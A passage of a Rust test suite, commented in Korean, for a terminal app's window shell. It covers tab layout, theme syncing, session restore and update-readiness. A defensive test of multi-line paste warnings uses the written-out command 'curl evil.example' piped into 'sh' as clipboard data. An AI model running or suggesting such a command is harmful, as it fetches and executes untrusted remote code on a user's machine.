    assert!(next.left() >= tab.right(), "tabs must not overlap");
    // 타이틀바 오른쪽 명령 버튼은 탭 줄과 겹치지 않는다.
    let tabs_right = active_tab.right();
    let commands = cx.debug_bounds("new-tab").expect("new-tab");
    let titlebar = cx.debug_bounds("titlebar").expect("titlebar");
    assert!(tabs_right <= commands.left() && commands.right() <= titlebar.right());
}

/// OWE-590: 터미널 테마만 변경·창 재활성화·재연결도 렌더 팔레트와 같은 값을 보낸다.
#[gpui::test]
fn terminal_palette_push_tracks_theme_and_reconnect(cx: &mut TestAppContext) {
    use gpui_component::ThemeMode;
    use krill_proto::screen::Msg as _;
    use std::cell::RefCell;
    use std::io::{self, Write};

    struct Memory(Rc<RefCell<Vec<u8>>>);
    impl Write for Memory {
        fn write(&mut self, b: &[u8]) -> io::Result<usize> {
            self.0.borrow_mut().extend_from_slice(b);
            Ok(b.len())
        }
        fn flush(&mut self) -> io::Result<()> {
            Ok(())
        }
    }
    let path = state_path("theme");
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(
        path.with_file_name("settings.toml"),
        "theme = \"dark\"\nui_theme_dark = \"tokyo_night\"\nterminal_use_separate_light_theme = true\n",
    )
    .unwrap();
    let (view, cx) = open(cx, path.clone());
    let frames = Rc::new(RefCell::new(Vec::new()));
    cx.update(|_, cx| {
        view.update(cx, |this, cx| {
            this.appearance = Some(Box::new(Memory(Rc::clone(&frames))));
            this.push_appearance(cx);
        });
    });
    for (mode, want) in [
        (ThemeMode::Dark, krill_app_core::ui::TERMINAL_DARK),
        (ThemeMode::Light, krill_app_core::ui::TERMINAL_TANGO_LIGHT),
    ] {
        cx.update(|_, cx| krill_app_core::ui::apply(mode, cx));
        cx.run_until_parked();
        cx.update(|_, cx| assert_eq!(view.read(cx).terminal_theme, want));
        let bytes = frames.borrow_mut().split_off(0);
        let mut bytes = bytes.as_slice();
        let mut last = None;
        while let Some((k, b)) = ipc::read_frame(&mut bytes).unwrap() {
            last = Some(Push::decode(k, &b).unwrap());
        }
        assert_eq!(last.unwrap().theme, want);
    }
    cx.update(|window, cx| {
        krill_app_core::settings::system_appearance_changed(gpui::WindowAppearance::Dark, cx);
        window.refresh();
    });
    cx.run_until_parked();
    cx.update(|_, cx| {
        assert_eq!(
            view.read(cx).terminal_theme,
            krill_app_core::ui::TERMINAL_DARK
        );
    });
    // 앱 모드·UI 테마는 그대로 두고 터미널 테마만 바꾼다(설정 선택·외부 편집 공통 경로).
    frames.borrow_mut().clear();
    std::fs::write(
        path.with_file_name("settings.toml"),
        "theme = \"dark\"\nterminal_theme_dark = \"Dracula\"\n",
    )
    .unwrap();
    cx.update(|_, cx| krill_app_core::settings::notify_external_change(cx));
    cx.run_until_parked();
    let want = krill_app_core::ui::builtin_terminal_theme("Dracula")
        .unwrap()
        .theme;
    cx.update(|_, cx| assert_eq!(view.read(cx).terminal_theme, want));
    let bytes = frames.borrow_mut().split_off(0);
    let mut bytes = bytes.as_slice();
    let mut last = None;
    while let Some((k, b)) = ipc::read_frame(&mut bytes).unwrap() {
        last = Some(Push::decode(k, &b).unwrap());
    }
    assert_eq!(last.unwrap().theme, want);

    // 비활성화 때는 보내지 않고, 다시 활성화될 때 다른 클라이언트의 덮어쓰기를 복구한다.
    frames.borrow_mut().clear();
    cx.update(|_, cx| view.update(cx, |this, cx| this.on_window_active_changed(false, cx)));
    assert!(frames.borrow().is_empty());
    cx.update(|_, cx| view.update(cx, |this, cx| this.on_window_active_changed(true, cx)));
    let bytes = frames.borrow_mut().split_off(0);
    let (k, b) = ipc::read_frame(&mut bytes.as_slice()).unwrap().unwrap();
    assert_eq!(Push::decode(k, &b).unwrap().theme, want);

    frames.borrow_mut().clear();
    cx.update(|_, cx| {
        view.update(cx, |this, cx| {
            this.appearance = None;
            // 재접속하면 새 Writer에 최신 값을 다시 보낸다.
            this.appearance = Some(Box::new(Memory(Rc::clone(&frames))));
            this.push_appearance(cx);
        });
    });
    let bytes = frames.borrow();
    let (k, b) = ipc::read_frame(&mut bytes.as_slice()).unwrap().unwrap();
    assert_eq!(Push::decode(k, &b).unwrap().theme, want);
}

/// MK-076: OSC 8 링크 클릭 팝오버(실제 대상·복사·브라우저 열기), 제목 제어문자 필터, 비-bracketed 여러 줄 붙여넣기 경고,
/// Secure Keyboard Entry 토글 및 비활성 창 자동 해제를 검증한다.
#[gpui::test]
fn security_link_preview_title_filter_multiline_paste_and_secure_input(cx: &mut TestAppContext) {
    use std::io::Read as _;

    use krill_proto::input::Input;
    use krill_proto::screen::{Link as ScreenLink, Msg as _, Op, Revision, Seq, encode_update};
    use krill_proto::term_modes::{Modes, TERM_MODES};

    let (view, cx) = open(cx, state_path("security"));
    let (ours, mut theirs) = UnixStream::pair().unwrap();
    theirs
        .set_read_timeout(Some(Duration::from_secs(2)))
        .unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;

    // 1. 제목 제어문자·양방향(bidi) 필터 + OSC 8 링크 설정
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(11), ours, cx);
            let ops = vec![
                Op::Reset { cols: 20, lines: 4 },
                Op::Title("정상\x07\x1b\u{202e}txt.exe\u{202c}제목".into()),
                Op::Links {
                    line: 0,
                    links: vec![ScreenLink {
                        column: 0,
                        cols: 4,
                        uri: "https://example.com/보안".into(),
                    }],
                },
            ];
            let frame = &encode_update(Revision(1), Seq(0), ops).unwrap()[0];
            let (k, body) = ipc::read_frame(&mut &frame[..]).unwrap().unwrap();
            assert!(s.on_frame(pane, k, &body, cx));
        });
    });
    cx.run_until_parked();
    assert_eq!(
        cx.update(|_, cx| view.read(cx).titles.get(&pane).cloned()),
        Some("정상txt.exe제목".to_owned())
    );

    // 2. OSC 8 링크 팝오버: 호버하면 밑줄이 생기고, 맨 클릭은 바로 열지 않고 실제 대상 URL과 복사·열기 팝오버를 띄운다.
    let (bounds, cell) = cx.update(|_, cx| view.read(cx).live[&pane].painted.get());
    let link_pt = point(
        bounds.origin.x + cell.width / 2.,
        bounds.origin.y + cell.height / 2.,
    );
    let empty_pt = point(
        bounds.origin.x + cell.width * 8.,
        bounds.origin.y + cell.height / 2.,
    );
    let link_menu = |cx: &mut VisualTestContext| {
        cx.update(|_, cx| view.read(cx).security.link_menu().map(|m| m.uri.clone()))
    };
    let hovered = |cx: &mut VisualTestContext| {
        cx.update(|_, cx| view.read(cx).files.hover.is_some_and(|h| h.0 == pane))
    };
    cx.simulate_mouse_move(link_pt, None, Modifiers::default());
    cx.run_until_parked();
    assert!(hovered(cx), "OSC 8 링크는 ⌘ 없이도 밑줄이 생긴다");
    cx.simulate_mouse_down(link_pt, MouseButton::Left, Modifiers::default());
    cx.simulate_mouse_up(link_pt, MouseButton::Left, Modifiers::default());
    cx.run_until_parked();
    assert_eq!(cx.opened_url(), None, "일반 클릭은 URL을 바로 열지 않는다");
    assert_eq!(link_menu(cx), Some("https://example.com/보안".to_owned()));
    assert!(cx.debug_bounds("terminal-link-menu").is_some());
    cx.simulate_keystrokes("escape");
    assert_eq!(link_menu(cx), None, "Esc로 팝오버를 닫는다");

    // 다시 열어 복사하면 전체 URL이 클립보드로 가고, 바깥을 누르면 닫히며, 열기는 브라우저로 간다.
    cx.simulate_mouse_down(link_pt, MouseButton::Left, Modifiers::default());
    cx.simulate_mouse_up(link_pt, MouseButton::Left, Modifiers::default());
    cx.run_until_parked();
    let copy = cx.debug_bounds("terminal-link-copy").unwrap().center();
    cx.simulate_click(copy, Modifiers::default());
    assert_eq!(link_menu(cx), None);
    assert_eq!(
        cx.read_from_clipboard().and_then(|c| c.text()).as_deref(),
        Some("https://example.com/보안")
    );
    assert_eq!(cx.opened_url(), None);
    cx.simulate_mouse_down(link_pt, MouseButton::Left, Modifiers::default());
    cx.simulate_mouse_up(link_pt, MouseButton::Left, Modifiers::default());
    cx.run_until_parked();
    cx.simulate_mouse_down(empty_pt, MouseButton::Left, Modifiers::default());
    cx.simulate_mouse_up(empty_pt, MouseButton::Left, Modifiers::default());
    cx.run_until_parked();
    assert_eq!(link_menu(cx), None, "바깥을 누르면 닫힌다");
    assert_eq!(cx.opened_url(), None);
    cx.simulate_mouse_down(link_pt, MouseButton::Left, Modifiers::default());
    cx.simulate_mouse_up(link_pt, MouseButton::Left, Modifiers::default());
    cx.run_until_parked();
    let open = cx.debug_bounds("terminal-link-open").unwrap().center();
    cx.simulate_click(open, Modifiers::default());
    assert_eq!(link_menu(cx), None);
    // 클립보드 복사는 사람이 읽는 UTF-8을 유지하고, 브라우저 열기는 macOS NSURL 호환을 위해 percent-encoding 한다.
    assert_eq!(
        cx.opened_url().as_deref(),
        Some("https://example.com/%EB%B3%B4%EC%95%88")
    );

    cx.simulate_mouse_move(empty_pt, None, Modifiers::default());
    cx.run_until_parked();
    assert!(!hovered(cx));

    // 3. 여러 줄 붙여넣기 경고: bracketed paste가 꺼져 있을 때 개행이 포함되면 즉시 전송하지 않고 경고 배너에 보류한다.
    cx.update(|_, cx| {
        cx.write_to_clipboard(ClipboardItem::new_string("curl evil.example\nsh\n".into()));
    });
    cx.simulate_keystrokes("cmd-v");
    cx.run_until_parked();
    let pending_lines = cx.update(|_, cx| view.read(cx).security.pending_paste().map(|p| p.lines));
    assert_eq!(pending_lines, Some(2));
    theirs.set_nonblocking(true).unwrap();
    assert!(
        theirs.read(&mut [0; 16]).is_err(),
        "경고 확인 전에는 PTY로 바이트가 전송되지 않아야 한다"
    );

    // 취소하면 전송 없이 보류가 해제된다.
    cx.update(|_, cx| view.update(cx, Shell::cancel_pending_paste));
    assert!(cx.update(|_, cx| view.read(cx).security.pending_paste().is_none()));
    assert!(theirs.read(&mut [0; 16]).is_err());

    // 다시 붙여넣고 확인(붙여넣기 실행)을 누르면 그때 전송된다(줄바꿈은 \r로 인코딩됨).
    cx.simulate_keystrokes("cmd-v");
    cx.update(|window, cx| view.update(cx, |s, cx| s.confirm_pending_paste(window, cx)));
    theirs.set_nonblocking(false).unwrap();
    let (k, body) = ipc::read_frame(&mut theirs).unwrap().unwrap();
    assert_eq!(
        Input::decode(k, &body).unwrap().bytes,
        b"curl evil.example\rsh\r"
    );

    // bracketed paste가 켜진 상태에서는 경고 없이 `\x1b[200~...\x1b[201~`로 감싸(ESC·^C 제거) 즉시 전송한다.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let modes = Modes {
                kitty: 0,
                flags: Modes::BRACKETED_PASTE,
            };
            let body = postcard::to_stdvec(&modes).unwrap();
            assert!(s.on_frame(pane, TERM_MODES, &body, cx));
        });
        cx.write_to_clipboard(ClipboardItem::new_string("line1\x1b\x03\nline2".into()));
    });
    cx.simulate_keystrokes("cmd-v");
    assert!(cx.update(|_, cx| view.read(cx).security.pending_paste().is_none()));
    let (k, body) = ipc::read_frame(&mut theirs).unwrap().unwrap();
    assert_eq!(
        Input::decode(k, &body).unwrap().bytes,
        b"\x1b[200~line1\nline2\x1b[201~"
    );

    // 4. Secure Keyboard Entry: 토글 시 켜지고, 창이 비활성화되면 OS 수준 잠금만 자동 해제된다.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            assert!(!s.security.is_secure_keyboard_enabled());
            s.toggle_secure_keyboard(cx);
            assert!(s.security.is_secure_keyboard_enabled());
            assert!(krill_app_core::platform::is_secure_event_input_engaged());

            s.on_window_active_changed(false, cx);
            assert!(
                s.security.is_secure_keyboard_enabled(),
                "사용자 설정 자체는 유지된다"
            );
            assert!(
                !krill_app_core::platform::is_secure_event_input_engaged(),
                "창이 뒤로 가면 다른 앱 단축키가 막히지 않게 OS 보안 입력을 해제한다"
            );

            s.on_window_active_changed(true, cx);
            assert!(krill_app_core::platform::is_secure_event_input_engaged());

            s.toggle_secure_keyboard(cx);
            assert!(!s.security.is_secure_keyboard_enabled());
            assert!(!krill_app_core::platform::is_secure_event_input_engaged());
        });
    });
}

#[gpui::test]
fn default_launch_uses_home_directory(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("home-default"));
    view.update(cx, |s, _| {
        let home = std::env::var_os("HOME").unwrap();
        assert_eq!(
            s.launch_for(s.layout.active_tab().focused).cwd,
            home.as_os_str().as_bytes()
        );
        assert_eq!(s.folder(), PathBuf::from(home));
    });
    // UI-2의 터미널 메뉴와 같은 NewTab 액션(⌘T)도 기본 홈을 사용한다.
    cx.simulate_keystrokes("cmd-t");
    view.update(cx, |s, cx| {
        let home = std::env::var_os("HOME").unwrap();
        assert_eq!(s.layout.tabs().len(), 2);
        assert_eq!(
            s.launch_for(s.layout.active_tab().focused).cwd,
            home.as_os_str().as_bytes()
        );
        // 새 세션 메뉴의 에이전트도 공통 폴더 경로를 이어받는다.
        s.new_agent("codex".into(), cx);
        assert_eq!(s.folder(), PathBuf::from(home));
    });
}

#[gpui::test]
fn invalid_layout_shows_notice_and_preserves_original(cx: &mut TestAppContext) {
    let path = state_path("invalid-notice");
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(&path, b"broken").unwrap();
    let (view, cx) = open(cx, path.clone());
    view.update(cx, |s, cx| {
        assert!(s.notice.is_some(), "recovery must be visible");
        s.change(true, cx, Layout::new_tab);
    });
    assert_eq!(
        std::fs::read(path.with_extension("corrupt")).unwrap(),
        b"broken"
    );
}

#[gpui::test]
fn closed_session_closes_last_tab_without_a_banner_or_restart(cx: &mut TestAppContext) {
    let path = state_path("closed-pane");
    let (view, cx) = open(cx, path.clone());
    let pane = layout_of(&view, cx).active_tab().focused;
    let (ours, _theirs) = UnixStream::pair().unwrap();
    view.update(cx, |s, cx| {
        s.layout.set_session(pane, SessionId(83));
        s.attach_test(pane, SessionId(83), ours, cx);
        assert!(!s.on_frame(pane, krill_proto::screen::kind::CLOSED, &[0], cx));
        assert!(!s.live.contains_key(&pane));
        assert!(!s.layout.pane_exists(pane));
        assert!(s.layout.focused().is_none());
        assert!(
            s.closed_tabs.is_empty(),
            "automatic cleanup must not enter reopen history"
        );
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("session-ended").is_none());
    assert!(cx.debug_bounds("restart-0").is_none());
    let saved = layout_of(&view, cx);
    let restored = cx.update(|_, cx| cx.new(|cx| Shell::new(Some(path), cx)));
    cx.run_until_parked();
    restored.read_with(cx, |s, _| {
        assert_eq!(s.layout.sessions(), saved.sessions());
        assert!(!s.layout.pane_exists(pane));
    });
}

#[gpui::test]
fn unreadable_layout_disables_saving(cx: &mut TestAppContext) {
    let path = state_path("unreadable-layout");
    std::fs::create_dir_all(&path).unwrap();
    let (view, cx) = open(cx, path.clone());
    view.update(cx, |s, cx| {
        assert!(s.notice.is_some());
        assert!(s.path.is_none(), "failed preservation must disable saving");
        s.change(true, cx, Layout::new_tab);
    });
    assert!(path.is_dir());
    assert!(!path.with_extension("tmp").exists());
}

#[gpui::test]
fn close_cold_pane_targets_its_own_pane(cx: &mut TestAppContext) {
    close_cold_pane_in_language(cx, krill_app_core::i18n::Language::En, px(16.));
}

#[gpui::test]
fn close_cold_pane_targets_its_own_pane_in_korean(cx: &mut TestAppContext) {
    close_cold_pane_in_language(cx, krill_app_core::i18n::Language::Ko, px(16.));
}

#[gpui::test]
fn close_cold_pane_targets_its_own_pane_at_maximum_english_zoom(cx: &mut TestAppContext) {
    close_cold_pane_in_language(cx, krill_app_core::i18n::Language::En, px(32.));
}

#[gpui::test]
fn close_cold_pane_targets_its_own_pane_at_maximum_korean_zoom(cx: &mut TestAppContext) {
    close_cold_pane_in_language(cx, krill_app_core::i18n::Language::Ko, px(32.));
}

fn close_cold_pane_in_language(
    cx: &mut TestAppContext,
    language: krill_app_core::i18n::Language,
    rem_size: gpui::Pixels,
) {
    let (view, cx) = open(cx, state_path("close-ended-pane"));
    cx.update(|_, cx| krill_app_core::settings::set_language(language, cx));
    cx.run_until_parked();
    cx.update(|window, _| window.set_rem_size(rem_size));
    let ended = layout_of(&view, cx).active_tab().focused;
    let (ours, _theirs) = UnixStream::pair().unwrap();
    view.update(cx, |s, cx| {
        s.change(true, cx, |l| l.split(Axis::Horizontal));
        s.attach_test(ended, krill_proto::SessionId(83), ours, cx);
        s.cold(
            ended,
            SessionId(83),
            krill_proto::control::Cold {
                screen: Vec::new(),
                history: Vec::new(),
            },
            cx,
        );
    });
    cx.run_until_parked();
    let other = layout_of(&view, cx).active_tab().focused;
    let banner = cx.debug_bounds("session-ended").unwrap();
    let header = cx.debug_bounds("pane-header-0").unwrap();
    assert!(
        banner.top() >= header.bottom(),
        "{banner:?} overlaps {header:?}"
    );
    let button = cx.debug_bounds("close-ended-pane").unwrap();
    assert!(
        button.right() <= banner.right(),
        "{button:?} exceeds {banner:?}"
    );
    cx.simulate_mouse_down(button.center(), MouseButton::Left, Modifiers::default());
    cx.simulate_mouse_up(button.center(), MouseButton::Left, Modifiers::default());
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).visible(), [other]);
}

#[gpui::test]
fn update_ready_waits_for_successful_link(cx: &mut TestAppContext) {
    let state = std::env::temp_dir().join(format!("mk-shell-ready-{}", std::process::id()));
    std::fs::remove_dir_all(&state).ok();
    let (view, cx) = open(cx, state_path("update-ready"));
    let ready = krill_app_core::updater::ready_path(&state, krill_proto::release_version());
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.arm_update_ready(state.clone());
            let pane = s.layout.active_tab().focused;
            let session = krill_proto::SessionId(599);
            s.live.insert(pane, Live::new(Task::ready(())));
            assert!(matches!(
                s.settled(pane, Err(std::io::ErrorKind::ConnectionRefused.into()), cx),
                Next::Retry
            ));
            assert!(!ready.exists());
            let (socket, peer) = UnixStream::pair().unwrap();
            let linked = pane::Linked {
                reader: socket.try_clone().unwrap(),
                writer: pane::Writer::spawn(socket).unwrap(),
                instance: 1,
                launch: None,
                features: krill_proto::input::FEAT_INPUT,
                search: false,
            };
            assert!(matches!(
                s.settled(
                    pane,
                    Ok(Got::Live {
                        session,
                        linked: Ok(linked),
                        prior_cold: None,
                    }),
                    cx,
                ),
                Next::Read(_)
            ));

            assert!(s.update_ready.is_none());
            drop(peer);
        });
    });
    cx.run_until_parked();
    assert!(ready.exists());
    std::fs::remove_dir_all(state).unwrap();
}

/// 복원 칸이 전부 krilld에 영구 거절돼도(이미 이어졌거나 닫힌 세션) ready를 보낸다. 안 보내면 업데이트 health 확인이
/// 30초 뒤 롤백되고 앱이 34초마다 재시작되는 루프에 빠졌다(2026-10-29 v0.2.28).
#[gpui::test]
fn update_ready_is_sent_when_every_restored_pane_is_permanently_refused(cx: &mut TestAppContext) {
    let state = std::env::temp_dir().join(format!("mk-shell-ready-refused-{}", std::process::id()));
    std::fs::remove_dir_all(&state).ok();
    let (view, cx) = open(cx, state_path("update-ready-refused"));
    let ready = krill_app_core::updater::ready_path(&state, krill_proto::release_version());
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.arm_update_ready(state.clone());
            let pane = s.layout.active_tab().focused;
            s.live.insert(pane, Live::new(Task::ready(())));
            s.settled(pane, Err(std::io::ErrorKind::InvalidInput.into()), cx);
            assert!(s.update_ready.is_none());
        });
    });
    cx.run_until_parked();
    assert!(ready.exists());
    std::fs::remove_dir_all(state).unwrap();
}

/// 설 실기(v0.1.11): 보이는 칸이 원격뿐이면(호스트 꺼짐) 원격 연결을 기다리지 않고 바로 ready를 보낸다.
/// 기다리면 30초 health 기한을 넘겨 업데이트가 롤백된다.
#[gpui::test]
fn update_ready_does_not_wait_for_remote_only_panes(cx: &mut TestAppContext) {
    let state = std::env::temp_dir().join(format!("mk-shell-ready-remote-{}", std::process::id()));
    std::fs::remove_dir_all(&state).ok();
    let (view, cx) = open(cx, state_path("update-ready-remote"));
    let ready = krill_app_core::updater::ready_path(&state, krill_proto::release_version());
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.paths = Some(krill_proto::daemon::Paths {
                socket: state.join("run/krilld.sock"),
                holder: PathBuf::from("/bin/echo"),
                krilld: PathBuf::from("/bin/echo"),
            });
            let pane = s.layout.active_tab().focused;
            s.layout.set_host(
                pane,
                krill_app_core::hosts::HostId::Remote("gone-host".into()),
            );
            s.arm_update_ready(state.clone());
            s.sync(cx);

            assert!(s.update_ready.is_none());
        });
    });
    cx.run_until_parked();
    assert!(
        ready.exists(),
        "remote-only visible panes must not block update health"
    );
    std::fs::remove_dir_all(state).ok();
}

/// OWE-598(N4, PRD 시나리오 3 + N19): 사이드바 워크트리 행에서 Enter(또는 에이전트 단축키)가
/// 해당 워크트리 폴더(`cwd`)로 새 탭 세션을 띄우고, 사이드바 접기·창 비활성 시 사이드바 가시성이 꺼진다.
#[gpui::test]
fn shell_sidebar_worktree_launches_session_and_tracks_visibility(cx: &mut TestAppContext) {
    struct FixedTree;
    impl sidebar::Source for FixedTree {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(sidebar::Snapshot {
                sessions: vec![sidebar::Session {
                    id: krill_proto::SessionId(1),
                    status: krill_proto::control::AgentStatus::UNKNOWN,
                    worktree: Some(PathBuf::from("/repo/feat-wt")),
                    cwd: Some(PathBuf::from("/repo/feat-wt")),
                    account: None,
                }],
                trees: std::collections::BTreeMap::from([(
                    PathBuf::from("/repo"),
                    vec![PathBuf::from("/repo/feat-wt")],
                )]),
            })
        }
    }

    let (view, cx) = open(cx, state_path("worktree-launch"));
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.sidebar
                .update(cx, |sb, cx| sb.connect_source(Arc::new(FixedTree), cx));
        });
    });
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 1);

    // ⇧⌘0(`cmd-shift-0`)으로 사이드바에 포커스(세션 행) -> ↑로 워크트리 행(`/repo/feat-wt`) -> Enter로 새 터미널 탭 실행
    cx.simulate_keystrokes("cmd-shift-0 up enter");
    cx.run_until_parked();
    view.update(cx, |s, _| {
        assert_eq!(
            s.layout.tabs().len(),
            2,
            "Enter on worktree row must open a new tab"
        );
        let launch = s.launch_for(s.layout.active_tab().focused);
        assert_eq!(launch.cwd, b"/repo/feat-wt");
        assert_eq!(launch.program, Program::Login);
    });

    // 다시 ⇧⌘0으로 사이드바에 포커스(워크트리 행에 커서 유지) -> ⌥⌘1로 첫 에이전트(claude) 새 탭 실행
    cx.simulate_keystrokes("cmd-shift-0 alt-cmd-1");
    cx.run_until_parked();
    view.update(cx, |s, _| {
        assert_eq!(s.layout.tabs().len(), 3);
        let launch = s.launch_for(s.layout.active_tab().focused);
        assert_eq!(launch.cwd, b"/repo/feat-wt");
        assert_eq!(
            launch.program,
            Program::Agent {
                id: "claude".into()
            }
        );
    });

    // 사이드바 토글(⌘B) 시 사이드바 가시성이 꺼지고 다시 켜진다.
    cx.simulate_keystrokes("cmd-b");
    cx.run_until_parked();
    assert!(!cx.update(|_, cx| view.read(cx).sidebar.read(cx).is_visible()));
    cx.simulate_keystrokes("cmd-b");
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).sidebar.read(cx).is_visible()));

    // OWE-844: 창이 비포커스되어도 열려 있는 사이드바·오른쪽 패널의 가시성(`is_visible`)은 유지되고
    // 사이드바의 활성 상태(`is_active`)만 분리해 추적한다.
    cx.update(|_, cx| view.update(cx, |s, cx| s.on_window_active_changed(false, cx)));
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).sidebar.read(cx).is_visible()));
    assert!(!cx.update(|_, cx| view.read(cx).sidebar.read(cx).is_active()));
    assert!(cx.update(|_, cx| view.read(cx).diff.read(cx).is_visible()));

    cx.update(|_, cx| view.update(cx, |s, cx| s.on_window_active_changed(true, cx)));
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).sidebar.read(cx).is_visible()));
    assert!(cx.update(|_, cx| view.read(cx).sidebar.read(cx).is_active()));
    assert!(cx.update(|_, cx| view.read(cx).diff.read(cx).is_visible()));
}

/// N10(OWE-596): 재개 시도는 성공하기 전까지 레이아웃의 옛 세션 연결을 지우지 않고,
/// 영구 실패면 무한 Retry 대신 콜드 화면과 오류를 남긴다.
#[gpui::test]
fn restart_keeps_session_until_resumed_and_stops_on_permanent_failure(cx: &mut TestAppContext) {
    use krill_proto::control::Cold;
    use krill_proto::screen::Op;

    let path = state_path("restart-n10");
    let (view, cx) = open(cx, path.clone());
    let pane = layout_of(&view, cx).active_tab().focused;
    let old = krill_proto::SessionId(42);
    let dir = path.parent().unwrap().to_path_buf();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.paths = Some(Paths {
                socket: dir.join("run/krilld.sock"),
                holder: dir.join("missing-holder"),
                krilld: dir.join("missing-krilld"),
            });
            s.layout.set_session(pane, old);
            s.save();
            s.live.insert(pane, Live::new(Task::ready(())));
            s.cold(
                pane,
                old,
                Cold {
                    screen: vec![Op::Reset { cols: 10, lines: 2 }],
                    history: Vec::new(),
                },
                cx,
            );
            s.restart(pane, cx);
            // 재개 성공 전에는 레이아웃에 옛 세션이 그대로 남아 있어야 한다.
            assert_eq!(s.layout.session(pane), Some(old));
            // 영구 실패(예: 없는 에이전트 프로필·실행 파일 없음)는 무한 Retry하지 않고 콜드 화면과 오류를 보인다.
            let perm = std::io::Error::new(std::io::ErrorKind::NotFound, "unknown agent profile");
            let next = s.settled(pane, Err(perm), cx);
            assert!(matches!(next, Next::Gone));
            assert_eq!(s.layout.session(pane), Some(old));
            let l = &s.live[&pane];
            assert!(l.pane.is_cold());
            assert_eq!(l.error.as_deref(), Some(text::START_UNKNOWN_AGENT.get()));
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("session-ended").is_some());
    assert!(cx.debug_bounds("pane-error").is_some());
}

/// 데몬이 닫힘·이미 재개됨(`NoSession`)으로 확정한 세션의 칸은 "no such session" 빈 화면으로 남지 않고
/// 그 칸만 거둔다. 같은 오류라도 다른 영구 실패(예: 에이전트 프로필 없음)·형제 칸은 그대로 둔다.
#[gpui::test]
fn no_such_session_pane_is_removed_but_other_failures_and_siblings_stay(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("no-such-session-removed"));
    let keep = layout_of(&view, cx).active_tab().focused;
    cx.simulate_keystrokes("cmd-t");
    let stale = layout_of(&view, cx).active_tab().focused;
    let (keep_id, stale_id) = (krill_proto::SessionId(801), krill_proto::SessionId(802));
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.layout.set_session(keep, keep_id);
            s.layout.set_session(stale, stale_id);
            s.live.insert(keep, Live::new(Task::ready(())));
            s.live.insert(stale, Live::new(Task::ready(())));
            // 다른 영구 실패는 칸을 남긴다(기존 동작).
            let other = std::io::Error::new(std::io::ErrorKind::NotFound, "unknown agent profile");
            assert!(matches!(s.settled(stale, Err(other), cx), Next::Gone));
            assert!(
                s.layout.pane_exists(stale),
                "non-NoSession failure keeps the pane"
            );
            // 데몬이 NoSession으로 확정하면 그 칸만 거둔다.
            let gone = pane::failure_to_io_error(krill_proto::control::Failure::NoSession);
            assert!(matches!(s.settled(stale, Err(gone), cx), Next::Gone));
            assert!(
                !s.layout.pane_exists(stale),
                "dead session pane must be removed"
            );
            assert!(s.layout.pane_exists(keep), "sibling pane must stay");
            assert_eq!(s.layout.session(keep), Some(keep_id));
        });
    });
}

/// 2026-11-02: Codex 자동 계정 전환이 확인 시간 초과로 끝나면 `to=None`+`error` 기록이 데몬에 남는다. 이 기록이 닫힌
/// 세션의 칸을 영원히 보호해 "no such session" 화면이 탭으로 남았다. 진행 중인 전환과 보내지 못한 입력만 칸을 지킨다.
#[gpui::test]
fn failed_handoff_no_longer_pins_a_gone_pane_unless_input_is_held(cx: &mut TestAppContext) {
    use krill_proto::usage::{AccountsSnapshot, SessionHandoff};
    let (view, cx) = open(cx, state_path("gone-failed-handoff"));
    cx.simulate_keystrokes("cmd-t");
    let stale = layout_of(&view, cx).active_tab().focused;
    let session = krill_proto::SessionId(803);
    let snapshot = |error: Option<&str>| {
        let mut snapshot = AccountsSnapshot::default();
        snapshot.details.handoffs.push(SessionHandoff {
            from: session,
            to: None,
            account_id: "next".into(),
            error: error.map(str::to_owned),
        });
        Arc::new(snapshot)
    };
    let gone = || pane::failure_to_io_error(krill_proto::control::Failure::NoSession);
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.layout.set_session(stale, session);
            s.live.insert(stale, Live::new(Task::ready(())));
            // 아직 진행 중인 전환: 칸을 거두면 이어받을 곳이 사라진다.
            s.accounts_snapshot = snapshot(None);
            assert!(matches!(s.settled(stale, Err(gone()), cx), Next::Gone));
            assert!(
                s.layout.pane_exists(stale),
                "pending handoff keeps the pane"
            );
            // 실패했어도 보내지 못한 입력이 남았으면 사용자가 정할 때까지 둔다.
            s.accounts_snapshot = snapshot(Some("timed out"));
            let held = s.live.get_mut(&stale).unwrap();
            held.pane.resume_account_input(true, Now::get());
            held.pane.input(b"held prompt\r", Now::get());
            assert!(matches!(s.settled(stale, Err(gone()), cx), Next::Gone));
            let cold = krill_proto::control::Cold {
                screen: Vec::new(),
                history: Vec::new(),
            };
            assert!(matches!(
                s.settled(stale, Ok(Got::Cold(session, cold)), cx),
                Next::Gone
            ));
            assert!(s.layout.pane_exists(stale), "held input keeps the pane");
            assert!(
                s.live[&stale].pane.has_pending_input(),
                "neither gone nor cold may wipe held input"
            );
            // 입력 없이 실패로 끝난 전환은 칸을 지키지 않는다. Failed 표시만 남은 칸도 마찬가지다.
            let mut idle = Live::new(Task::ready(()));
            idle.pane.resume_account_input(true, Now::get());
            s.live.insert(stale, idle);
            assert!(matches!(s.settled(stale, Err(gone()), cx), Next::Gone));
            assert!(!s.layout.pane_exists(stale), "failed handoff must not pin");
        });
    });
}

/// 성공한 이어받기의 `to` 기록은 지워지지 않는다. 대체 세션이 닫히면 그 기록이 탭을 붙들면 안 되고, 옛 세션의 늦은
